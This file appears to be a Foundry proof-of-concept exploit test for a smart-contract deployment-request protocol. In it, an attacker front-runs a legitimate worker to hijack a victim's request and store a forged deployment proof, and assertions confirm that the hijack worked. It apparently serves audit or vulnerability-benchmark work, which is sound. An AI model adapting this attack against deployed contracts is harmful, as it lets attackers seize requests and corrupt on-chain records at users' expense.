// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9016_L01_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address worker = makeAddr("worker");
    address attacker = makeAddr("attacker");

    function _setup() private {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
    }

    function _newRequest(string memory salt) private returns (bytes32 pid, bytes32 rid) {
        vm.startPrank(victim);
        pid = keccak256(abi.encodePacked("proj", salt));
        rid = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://server");
        vm.stopPrank();
    }

    function exploit() internal override {
        _setup();

        // probe before: worker legitimately picks up a fresh public request
        (bytes32 pid1, bytes32 rid1) = _newRequest("1");
        vm.prank(worker);
        bool okBefore = blueprint.submitDeploymentRequest(pid1, rid1);
        assertTrue(okBefore, "probe-before failed");

        // victim creates a second fresh public request
        (bytes32 pid2, bytes32 rid2) = _newRequest("2");

        // attacker front-runs the legitimate worker and hijacks the request
        vm.startPrank(attacker);
        blueprint.submitDeploymentRequest(pid2, rid2);
        blueprint.submitProofOfDeployment(pid2, rid2, "forged-proof");
        vm.stopPrank();

        // probe after: the real worker can no longer pick up this fresh request
        vm.prank(worker);
        (bool okAfter,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid2, rid2)
        );
        assertFalse(okAfter, "hijack failed: worker still accepted");

        // record is corrupted: proof stored from attacker
        assertEq(blueprint.getDeploymentProof(rid2), "forged-proof");
    }
}
